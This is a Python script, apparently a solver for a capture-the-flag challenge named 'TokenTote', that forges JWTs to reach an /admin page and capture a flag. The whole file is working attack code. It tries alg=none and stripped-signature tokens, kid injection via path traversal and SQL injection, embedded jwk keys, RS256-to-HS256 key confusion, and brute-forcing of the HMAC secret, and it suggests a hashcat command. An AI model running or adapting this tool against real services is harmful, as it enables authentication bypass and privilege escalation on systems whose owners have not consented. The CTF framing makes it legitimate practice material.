#!/usr/bin/env python3
"""
TokenTote – forge a staff JWT and hit /admin.

  python3 jwt_solve.py https://TARGET/ [-w /usr/share/wordlists/rockyou.txt]

Attacks (in order):
  1. payload tamper, old signature kept     (signature not verified)
  2. alg=none / None / NONE / nOnE, empty or kept signature
  3. signature stripped / alg header removed
  4. kid injection -> empty / known key (/dev/null, path traversal, SQLi)
  5. jwk / jku embedded key
  6. RS256->HS256 confusion with any public key found on the server
  7. crack the HS256 secret (themed list + optional wordlist), re-sign
Each forged token is sent as Bearer header AND as `token` cookie.
"""
import argparse, base64, hashlib, hmac, itertools, json, re, sys
import requests

FLAG = re.compile(r"ctf7\{[^}]{1,200}\}")
ROLES = ["staff", "admin"]


def b64u(b):
    return base64.urlsafe_b64encode(b).decode().rstrip("=")


def b64ud(s):
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def enc(obj, spaced):
    return json.dumps(obj, separators=(", ", ": ") if spaced else (",", ":")).encode()


def sign(key, h64, p64, alg="HS256"):
    hf = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}[alg]
    return b64u(hmac.new(key, f"{h64}.{p64}".encode(), hf).digest())


class Target:
    def __init__(s, base):
        s.base = base.rstrip("/")
        s.tried = 0

    def check(s, tok, label):
        s.tried += 1
        for how in ("bearer", "cookie"):
            kw = {"headers": {"Authorization": f"Bearer {tok}"}} if how == "bearer" else {"cookies": {"token": tok}}
            try:
                r = requests.get(s.base + "/admin", timeout=15, allow_redirects=False, **kw)
            except Exception as e:
                print("   request error", e); continue
            m = FLAG.search(r.text)
            if m or r.status_code == 200:
                print(f"\n[+] {label}  ({how})  status={r.status_code}\n    token: {tok}")
                print(r.text[:2500])
                if m:
                    print("\n[+] FLAG:", m.group()); sys.exit(0)
            elif s.tried <= 3 or "role" in r.text.lower() and s.tried % 10 == 1:
                txt = re.sub(r"<[^>]+>|\s+", " ", r.text)[:200]
                print(f"    [{label}/{how}] {r.status_code}: {txt}")


def login(base):
    r = requests.post(base + "/login", data={"user": "guest", "pass": "guest"}, timeout=15, allow_redirects=False)
    for c in r.cookies.values():
        if c.count(".") == 2:
            return c
    m = re.search(r"eyJ[\w-]+\.eyJ[\w-]+\.[\w-]*", r.text + str(r.headers))
    if m:
        return m.group()
    r2 = requests.Session(); r2.post(base + "/login", data={"user": "guest", "pass": "guest"}, timeout=15)
    for c in r2.cookies.values():
        if c.count(".") == 2:
            return c
    return None


def themed():
    base = ["tokentote", "TokenTote", "token_tote", "token-tote", "tote", "token", "bag", "bags", "jwt", "secret",
            "jwtsecret", "jwt_secret", "jwt-secret", "secretkey", "secret_key", "key", "hs256", "HS256", "admin",
            "staff", "guest", "changeme", "password", "supersecret", "attitude", "boutique", "shop", "inventory",
            "signing", "signingkey", "sessions", "audit", "your-256-bit-secret", "your_secret_key", "s3cr3t",
            "mysecret", "default", "dev", "test", "123456", ""]
    out = set(base)
    for a, b in itertools.product(base, repeat=2):
        for s in ("", "_", "-"):
            out.add(a + s + b)
    for w in list(out):
        for suf in ("123", "1", "!", "2024", "2025", "2026", "_secret", "_key"):
            out.add(w + suf)
    return out


def crack(h64, p64, sig, alg, wordlist):
    def gen():
        yield from themed()
        if wordlist:
            with open(wordlist, "rb") as f:
                for line in f:
                    yield line.rstrip(b"\r\n").decode("latin-1")
    for n, w in enumerate(gen()):
        k = w.encode("latin-1", "ignore")
        if sign(k, h64, p64, alg) == sig:
            return k
        if n and n % 1_000_000 == 0:
            print(f"    ... {n:,} tried", flush=True)
    return None


def find_pubkeys(base):
    keys = []
    for p in ["/.well-known/jwks.json", "/jwks.json", "/jwks", "/.well-known/openid-configuration",
              "/public.pem", "/pubkey.pem", "/public.key", "/key.pem", "/static/public.pem", "/keys", "/api/keys"]:
        try:
            r = requests.get(base + p, timeout=10)
        except Exception:
            continue
        if r.status_code == 200 and ("BEGIN" in r.text or '"n"' in r.text or '"k"' in r.text):
            print(f"[*] key material at {p}")
            for m in re.findall(r"-----BEGIN [^-]+-----[\s\S]+?-----END [^-]+-----", r.text):
                keys.append(m.encode()); keys.append((m + "\n").encode())
            try:
                for jk in r.json().get("keys", []):
                    if jk.get("k"):
                        keys.append(b64ud(jk["k"]))
            except Exception:
                pass
    return keys


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("url")
    ap.add_argument("-w", "--wordlist")
    ap.add_argument("-t", "--token", help="use this JWT instead of logging in")
    ap.add_argument("-k", "--key", help="known HMAC secret")
    a = ap.parse_args()
    T = Target(a.url)

    tok = a.token or login(T.base)
    if not tok:
        sys.exit("[-] no JWT obtained from /login; pass it with -t")
    h64, p64, sig = tok.split(".")
    hdr, pl = json.loads(b64ud(h64)), json.loads(b64ud(p64))
    spaced = b", " in b64ud(p64)
    alg = hdr.get("alg", "HS256")
    print(f"[*] header  {hdr}\n[*] payload {pl}")
    T.check(tok, "original (baseline)")

    def payloads():
        for role in ROLES:
            p = dict(pl)
            for k in ("role", "roles", "group"):
                if k in p:
                    p[k] = role if isinstance(p[k], str) else [role]
            if not any(k in pl for k in ("role", "roles", "group")):
                p["role"] = role
            for extra in ({}, {"admin": True, "is_staff": True}):
                q = dict(p); q.update(extra)
                yield role, b64u(enc(q, spaced))

    print("\n[*] 1-3: signature not checked / alg none / stripped")
    for role, P in payloads():
        T.check(f"{h64}.{P}.{sig}", f"tamper keep-sig {role}")
        T.check(f"{h64}.{P}.", f"tamper empty-sig {role}")
        T.check(f"{h64}.{P}", f"tamper no-sig {role}")
        for none in ("none", "None", "NONE", "nOnE"):
            for H in ({"alg": none, "typ": "JWT"}, {"alg": none}, dict(hdr, alg=none)):
                for hh in {b64u(enc(H, spaced)), b64u(enc(H, False))}:
                    T.check(f"{hh}.{P}.", f"alg={none} {role}")
                    T.check(f"{hh}.{P}.{sig}", f"alg={none} keep-sig {role}")
        noalg = {k: v for k, v in hdr.items() if k != "alg"}
        T.check(f"{b64u(enc(noalg, spaced))}.{P}.", f"no alg header {role}")

    print("\n[*] 4: kid injection")
    kids = [("/dev/null", b""), ("../../../../../../dev/null", b""), ("../../../../dev/null", b""),
            ("../../../../../../../../dev/null", b""), ("/proc/sys/kernel/randomize_va_space", b"2\n"),
            ("' UNION SELECT 'x' -- ", b"x"), ("x' UNION SELECT 'x'--", b"x"), ("0", b""), ("", b"")]
    for role, P in payloads():
        for kid, key in kids:
            for alg2 in ("HS256",):
                H = b64u(enc(dict(hdr, alg=alg2, kid=kid), spaced))
                T.check(f"{H}.{P}.{sign(key, H, P, alg2)}", f"kid={kid!r} {role}")

    print("\n[*] 5: embedded jwk (oct key)")
    for role, P in payloads():
        k = b"tokentote_pwn"
        H = b64u(enc(dict(hdr, alg="HS256", jwk={"kty": "oct", "k": b64u(k)}), spaced))
        T.check(f"{H}.{P}.{sign(k, H, P)}", f"jwk oct {role}")

    print("\n[*] 6: public key confusion")
    for key in find_pubkeys(T.base):
        for role, P in payloads():
            H = b64u(enc(dict(hdr, alg="HS256"), spaced))
            T.check(f"{H}.{P}.{sign(key, H, P)}", f"alg confusion {role}")

    print("\n[*] 7: cracking HS secret")
    if alg not in ("HS256", "HS384", "HS512"):
        alg = "HS256"
    key = a.key.encode() if a.key else crack(h64, p64, sig, alg, a.wordlist)
    if key is None:
        print("[-] secret not found. Try:  hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt")
        open("jwt.txt", "w").write(tok + "\n")
        sys.exit(1)
    print(f"[+] secret = {key!r}")
    for role, P in payloads():
        T.check(f"{h64}.{P}.{sign(key, h64, P, alg)}", f"re-signed {role}")
    print("[-] re-signed tokens rejected – check the /admin messages printed above.")


if __name__ == "__main__":
    main()
